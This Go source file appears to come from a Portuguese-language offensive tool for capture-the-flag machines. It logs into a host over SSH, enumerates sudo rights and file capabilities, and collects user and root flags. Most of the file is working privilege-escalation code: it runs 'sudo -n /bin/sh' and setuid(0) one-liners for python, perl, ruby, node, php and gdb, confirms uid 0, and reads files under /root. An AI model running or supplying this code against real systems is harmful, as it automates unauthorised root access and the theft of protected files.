package main

import (
	"bytes"
	"fmt"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
)

type recon struct {
	cli     *ssh.Client
	timeout time.Duration
}

func novoRecon(cli *ssh.Client, timeout time.Duration) *recon {
	return &recon{cli: cli, timeout: timeout}
}

func (r *recon) exec(cmd string) string {
	return r.execTimeout(cmd, r.timeout)
}

func (r *recon) execTimeout(cmd string, limite time.Duration) string {
	sess, err := r.cli.NewSession()
	if err != nil {
		return ""
	}
	defer sess.Close()

	var buf bytes.Buffer
	sess.Stdout, sess.Stderr = &buf, &buf
	done := make(chan error, 1)
	if err := sess.Start(cmd); err != nil {
		return ""
	}
	go func() { done <- sess.Wait() }()
	select {
	case <-done:
	case <-time.After(limite):
		_ = sess.Signal(ssh.SIGKILL)
		_ = sess.Close()
		emitLog("warn", "comando excedeu "+limite.String()+": "+cmd)
	}
	return strings.TrimRight(buf.String(), "\n")
}

type identidade struct {
	uid   int
	user  string
	uname string
	host  string
}

func (r *recon) identidade() identidade {
	id := r.exec("id")
	return identidade{
		uid:   uidDe(id),
		user:  usuarioDe(id),
		uname: primeiraLinha(r.exec("uname -a")),
		host:  primeiraLinha(r.exec("hostname")),
	}
}

func (r *recon) rodar(o *options) int {
	n := 0

	home := r.exec("ls -la ~ 2>/dev/null")
	if home != "" {
		emit("loot", ev{"key": "home:" + o.user, "preview": clip(home, 2000), "bytes": len(home)})
		if !jsonOut {
			fmt.Printf("\n$ ls -la ~\n%s\n", home)
		}
	}

	flags := r.exec(`cat ~/user.txt /home/*/user.txt /home/*/user.flag 2>/dev/null`)
	for _, f := range flagsEm(flags) {
		emitFlag(f, "user.txt")
		n++
	}

	sudo := r.exec("sudo -n -l 2>&1")
	if a := sudoAchados(sudo); a != nil {
		emit("finding", ev{
			"ftype": a.ftype, "sev": a.sev,
			"title":  a.titulo,
			"detail": a.detalhe + " — saída: " + clip(sudo, 600),
			"host":   o.host,
			"cmds":   a.cmds,
		})
		n++
		if !jsonOut {
			fmt.Printf("\n[+] %s\n", a.titulo)
		}
	}

	limite := r.timeout
	if limite < 90*time.Second {
		limite = 90 * time.Second
	}
	caps := r.execTimeout("getcap -r / 2>/dev/null || /usr/sbin/getcap -r / 2>/dev/null", limite)
	for _, c := range capsPerigosas(caps) {
		emit("finding", ev{
			"ftype": "privesc-cap", "sev": "high",
			"title":  "capability em " + filepath.Base(c.caminho) + ": " + c.caps,
			"detail": c.porque,
			"host":   o.host,
			"cmds":   c.cmds,
			"alvo":   c.caminho,
		})
		n++
		if !jsonOut {
			fmt.Printf("\n[+] capability: %s %s\n    %s\n", c.caminho, c.caps, c.porque)
		}
	}
	return n
}

var (
	uidRe  = regexp.MustCompile(`uid=(\d+)\(([^)]*)\)`)
	flagRe = regexp.MustCompile(`(?i)\b(htb|flag)\{[^}\s]{4,120}\}`)

	sudoIrrestritoRe = regexp.MustCompile(`\(all(\s*:\s*all)?\)\s*(nopasswd:\s*)?all\b`)
)

func uidDe(idOut string) int {
	if m := uidRe.FindStringSubmatch(idOut); m != nil {
		if n, err := strconv.Atoi(m[1]); err == nil {
			return n
		}
	}
	return -1
}

func usuarioDe(idOut string) string {
	if m := uidRe.FindStringSubmatch(idOut); m != nil {
		return m[2]
	}
	return ""
}

func flagsEm(s string) []string {
	vistos, out := map[string]bool{}, []string{}
	for _, f := range flagRe.FindAllString(s, -1) {
		if !vistos[f] {
			vistos[f] = true
			out = append(out, f)
		}
	}
	return out
}

type achadoSudo struct {
	ftype, sev, titulo, detalhe string
	cmds                        []string
}

func sudoAchados(out string) *achadoSudo {
	l := strings.ToLower(out)
	if strings.Contains(l, "a password is required") || strings.Contains(l, "senha é necessária") ||
		strings.Contains(l, "may not run sudo") || strings.TrimSpace(out) == "" {
		return nil
	}
	if !strings.Contains(l, "nopasswd") && !strings.Contains(l, "(all") {
		return nil
	}
	if sudoIrrestritoRe.MatchString(l) {
		return &achadoSudo{
			ftype: "privesc-sudo-all", sev: "crit",
			titulo:  "sudo irrestrito sem senha",
			detalhe: "o usuário roda QUALQUER comando como root sem senha",
			cmds:    []string{"sudo -n /bin/sh"},
		}
	}
	return &achadoSudo{
		ftype: "privesc-sudo", sev: "high",
		titulo:  "sudo sem senha para comando específico",
		detalhe: "há alvo de sudo NOPASSWD: confira no GTFOBins o que o binário permite",
	}
}

type achadoCap struct {
	caminho, caps, porque string
	cmds                  []string
}

var capsSemantica = []struct {
	nome, porque string
}{
	{"cap_setuid", "o processo chama setuid(0) e vira root — escalada direta"},
	{"cap_setgid", "o processo assume qualquer grupo, inclusive os que dão acesso a disco e shadow"},
	{"cap_dac_override", "ignora permissão de leitura E ESCRITA em qualquer arquivo: /root, /etc/shadow, /etc/passwd"},
	{"cap_dac_read_search", "ignora permissão de leitura em qualquer arquivo e diretório: /root e as chaves de root"},
	{"cap_sys_admin", "quase root: monta sistemas de arquivos e mexe em namespaces"},
	{"cap_sys_ptrace", "anexa a processo de outro usuário e injeta código nele"},
}

func cmdsDeLeitura(caminho string) []string {
	base := filepath.Base(caminho)
	alvo := "/root/root.txt"
	switch {
	case strings.HasPrefix(base, "gdb"):
		return []string{
			`gdb -nx -ex "set pagination off" -ex "python import os; print(os.listdir('/root'))" -ex quit`,
			fmt.Sprintf(`gdb -nx -ex "set pagination off" -ex "python print(open('%s').read())" -ex quit`, alvo),
		}
	case strings.HasPrefix(base, "python"):
		return []string{fmt.Sprintf(`%s -c "print(open('%s').read())"`, base, alvo)}
	case strings.HasPrefix(base, "perl"):
		return []string{fmt.Sprintf(`%s -e 'open(F,"<","%s");print<F>'`, base, alvo)}
	case strings.HasPrefix(base, "ruby"):
		return []string{fmt.Sprintf(`%s -e 'puts File.read("%s")'`, base, alvo)}
	case strings.HasPrefix(base, "node"):
		return []string{fmt.Sprintf(`%s -e "console.log(require('fs').readFileSync('%s','utf8'))"`, base, alvo)}
	case strings.HasPrefix(base, "php"):
		return []string{fmt.Sprintf(`%s -r 'echo file_get_contents("%s");'`, base, alvo)}
	case strings.HasPrefix(base, "tclsh"):
		return []string{fmt.Sprintf(`echo 'puts [read [open %s]]' | %s`, alvo, base)}
	}
	return nil
}

func capsPerigosas(out string) []achadoCap {
	var achados []achadoCap
	for _, linha := range strings.Split(out, "\n") {
		l := strings.TrimSpace(linha)
		if l == "" {
			continue
		}
		caminho, caps, ok := strings.Cut(l, " ")
		if !ok {
			continue
		}
		caps = strings.TrimSpace(caps)
		var porques []string
		for _, s := range capsSemantica {
			if strings.Contains(caps, s.nome) {
				porques = append(porques, s.nome+": "+s.porque)
			}
		}
		if len(porques) == 0 {
			continue
		}
		a := achadoCap{caminho: caminho, caps: caps, porque: strings.Join(porques, "; ")}
		if strings.Contains(caps, "cap_dac_override") || strings.Contains(caps, "cap_dac_read_search") {
			a.cmds = cmdsDeLeitura(caminho)
			if len(a.cmds) > 0 {
				a.porque += ". Ajuste o caminho do arquivo: a capability lê qualquer um"
			}
		}
		achados = append(achados, a)
	}
	return achados
}

func primeiraLinha(s string) string {
	if i := strings.IndexByte(s, '\n'); i >= 0 {
		return strings.TrimSpace(s[:i])
	}
	return strings.TrimSpace(s)
}

func (r *recon) escalar(o *options, base identidade) {
	if base.uid == 0 {
		emitLog("info", "a sessão já chegou como root: não há o que escalar")
		return
	}
	tentativas := []struct{ nome, cmd string }{}

	sudo := r.exec("sudo -n -l 2>&1")
	if sudoIrrestritoRe.MatchString(strings.ToLower(sudo)) {
		tentativas = append(tentativas, struct{ nome, cmd string }{
			"sudo irrestrito sem senha", "sudo -n id -u"})
	}
	caps := r.execTimeout("getcap -r / 2>/dev/null || /usr/sbin/getcap -r / 2>/dev/null", 90*time.Second)
	for _, c := range capsPerigosas(caps) {
		if !strings.Contains(c.caps, "cap_setuid") {
			continue
		}
		if cmd := comandoSetuidUID(c.caminho); cmd != "" {
			tentativas = append(tentativas, struct{ nome, cmd string }{
				"cap_setuid em " + c.caminho, cmd})
		}
	}

	if len(tentativas) == 0 {
		emit("finding", ev{
			"ftype": "privesc-auto-falhou", "sev": "info",
			"title":  "nenhum vetor automático de escalada neste alvo",
			"detail": "sudo sem senha e cap_setuid não se aplicam aqui. O que o recon achou continua valendo para escalada manual — e o privesc enumera muito além disto.",
			"host":   o.host,
		})
		if !jsonOut {
			fmt.Println("[i] nenhum vetor automático — SEM ROOT")
		}
		return
	}

	for _, t := range tentativas {
		if !jsonOut {
			fmt.Printf("[>] tentando: %s\n    %s\n", t.nome, t.cmd)
		}
		emitLog("info", "tentando escalar por "+t.nome)
		saida := r.exec(t.cmd)
		if strings.TrimSpace(ultimaLinhaNumerica(saida)) != "0" {
			emitLog("warn", t.nome+" não devolveu uid 0: "+clip(strings.TrimSpace(saida), 200))
			continue
		}
		emit("finding", ev{
			"ftype": "privesc-root", "sev": "crit",
			"title":  "ROOT via " + t.nome,
			"detail": "o comando devolveu uid 0 no alvo — verificado, não inferido. Repita com: " + t.cmd,
			"host":   o.host,
			"cmds":   []string{t.cmd, strings.Replace(t.cmd, "id -u", "/bin/bash", 1)},
			"alvo":   t.nome,
		})
		if !jsonOut {
			fmt.Printf("[!] MODO ROOT — %s (uid 0 confirmado)\n", t.nome)
		}
		for _, f := range flagsEm(r.exec("sudo -n cat /root/*.txt 2>/dev/null || cat /root/*.txt 2>/dev/null")) {
			emitFlag(f, "/root")
		}
		return
	}

	emit("finding", ev{
		"ftype": "privesc-auto-falhou", "sev": "info",
		"title":  "os vetores automáticos não deram uid 0",
		"detail": "as tentativas rodaram e o `id -u` continuou diferente de 0. SEM ROOT: o acesso segue como " + base.user + ".",
		"host":   o.host,
	})
	if !jsonOut {
		fmt.Println("[i] SEM ROOT: nenhuma tentativa devolveu uid 0")
	}
}

func ultimaLinhaNumerica(s string) string {
	linhas := strings.Split(strings.TrimSpace(s), "\n")
	for i := len(linhas) - 1; i >= 0; i-- {
		l := strings.TrimSpace(linhas[i])
		if l == "" {
			continue
		}
		if _, err := strconv.Atoi(l); err == nil {
			return l
		}
	}
	return ""
}

func comandoSetuidUID(caminho string) string {
	base := filepath.Base(caminho)
	switch {
	case strings.HasPrefix(base, "python"):
		return base + ` -c 'import os;os.setuid(0);os.system("id -u")'`
	case strings.HasPrefix(base, "perl"):
		return base + ` -e 'use POSIX qw(setuid); setuid(0); system("id -u");'`
	case strings.HasPrefix(base, "ruby"):
		return base + ` -e 'Process::Sys.setuid(0); system("id -u")'`
	case strings.HasPrefix(base, "node"):
		return base + ` -e 'process.setuid(0); console.log(require("child_process").execSync("id -u").toString())'`
	case strings.HasPrefix(base, "php"):
		return base + ` -r 'posix_setuid(0); system("id -u");'`
	case strings.HasPrefix(base, "gdb"):
		return `gdb -nx -q -ex 'python import os; os.setuid(0); os.system("id -u")' -ex quit 2>/dev/null`
	}
	return ""
}
